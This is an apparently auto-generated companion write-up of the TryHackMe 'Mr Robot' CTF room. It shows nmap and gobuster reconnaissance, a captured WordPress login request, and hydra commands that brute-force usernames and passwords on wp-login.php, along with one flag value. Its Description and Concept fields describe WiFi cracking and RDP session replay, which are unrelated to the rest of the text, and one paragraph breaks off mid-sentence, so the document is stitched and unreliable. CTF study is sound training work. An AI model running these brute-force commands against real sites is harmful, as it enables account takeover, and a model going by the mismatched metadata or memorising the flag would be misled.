# THIS PAGE IS A WORK IN PROGRESS...

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FCC9BEE8BA04C541`
> Repository: beta-j/TryHackMe-Rooms
> Original path: WIP - Mr Robot CTF.md
> Source: https://github.com/beta-j/TryHackMe-Rooms/blob/707f177b673d11324a9bc8e60c237284d4c428b1/WIP%20-%20Mr%20Robot%20CTF.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** WIP Mr Robot CTF.md
**Difficulty:** 

## Description

TL;DR PROCEDURE Part 1 - Retrieving the WiFi SSID Part 2 - Retrieving the WiFi Password Part 3 - Decrypting and Analysing WiFi Traffic Part 4 - Decrypting and Replaying a RDP Session

## Concept

TL;DR PROCEDURE Part 1 - Retrieving the WiFi SSID Part 2 - Retrieving the WiFi Password Part 3 - Decrypting and Analysing WiFi Traffic Part 4 - Decrypting and Replaying a RDP Session

## Objective

Reproduce the documented solution for THIS PAGE IS A WORK IN PROGRESS... and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- FLAG 1 of 3
- FLAG 2 of 3

## Tools

nmap, gobuster, burpsuite, curl, file, hydra

## Phases

### flag_recovery: FLAG 1 of 3

HINT: Robots We are given a target IP and a one-word hint that seems to be in-keeping with the overall Mr Robot theme of the room. To start off, let's perform a NMAP scan just to see what services are running on the target: It looks like the server is just running a web-page which we can access by visiting http://{target_ip}/ in our browser. This brings up a cool simulated console: Trying to enter any of the commands offered on screen doesn't really lead anywhere, other than to give us some cool

**Expected:** root@ip-10-10-140-73:~/mrobot# nmap -sV {target_ip}

Starting Nmap 7.60 ( https://nmap.org ) at 2024-02-07 09:03 GMT
Nmap scan report for ip-10-10-90-47.eu-west-1.compute.internal ({target_ip})
Host is up (0.00051s latency).
Not shown: 997 filtered ports
PORT    STATE  SERVICE  VERSION
22/tcp  closed ssh
80/tcp  open   http     Apache httpd
443/tcp open   ssl/http Apache httpd
MAC Address: 02:14:FF:13:8D:17 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.79 seconds
...
root:~# curl http://{target_ip}/key-1-of-3.txt
0734030724b9

### flag_recovery: FLAG 2 of 3

Hint: There's something fishy about this wordlist... Why is it so long? We should also go ahead and download a copy of fsocity.dic. Having a look at its contents, it appears to be some kind of wordlist. Based on past expereinces with similar CTF challenges, this indicates that we'll probably be needing this wordlist to perform a bruteforce password cracking at some point later on. For the time being, let's take a closer look at the website and see whether we can find an interestiugn directories.

Documented artifact:
POST /wp-login.php HTTP/1.1
Host: {target_ip}
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/109.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 100
Origin: http://{target_ip}
Connection: close
Referer: http://{target_ip}/wp-login.php
Cookie: s_cc=true; s_fid=5C779EDA99811D07-07120F123BF26DC4; s_nr=1707297020912; s_sq=%5B%5BB%5D%5D; wordpress_test_cookie=WP+Cookie+check
Upgrade-Insecure-Requests: 1

log=admin&pwd=<REDACTED_SECRET>

**Expected:** root:~# gobuster dir -u http://{target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 1000 -q
/video (Status: 301)
/admin (Status: 301)
/wp-content (Status: 301)
/atom (Status: 301)
/0 (Status: 301)
/audio (Status: 301)
/feed (Status: 301)
/css (Status: 301)
/intro (Status: 200)
/images (Status: 301)
/sitemap (Status: 200)
/image (Status: 301)
/Image (Status: 301)
/wp-login (Status: 200)
/rss2 (Status: 301)
...
root:~# hydra -L fsocity.dic -p abcdef {target_ip} http-post-form "/wp-login.php:log=^USER^&pwd=<REDACTED_SECRET> username"
...
[DATA] attacking http-post-form://{target_ip}:80//wp-login.php:log=^USER^&pwd=<REDACTED_SECRET> username
[80][http-post-form] host: {target_ip}   login: Elliot   password: <REDACTED_SECRET>
...
root:~# hydra -l elliot -P fsocity.dic {target_ip} http-post-form "/wp-login.php:log=^USER^&pwd=<REDACTED_SECRET> password you entered"

## Source

- Repository: `beta-j/TryHackMe-Rooms`
- Path: `WIP - Mr Robot CTF.md`
- Commit: `707f177b673d11324a9bc8e60c237284d4c428b1`
- URL: https://github.com/beta-j/TryHackMe-Rooms/blob/707f177b673d11324a9bc8e60c237284d4c428b1/WIP%20-%20Mr%20Robot%20CTF.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
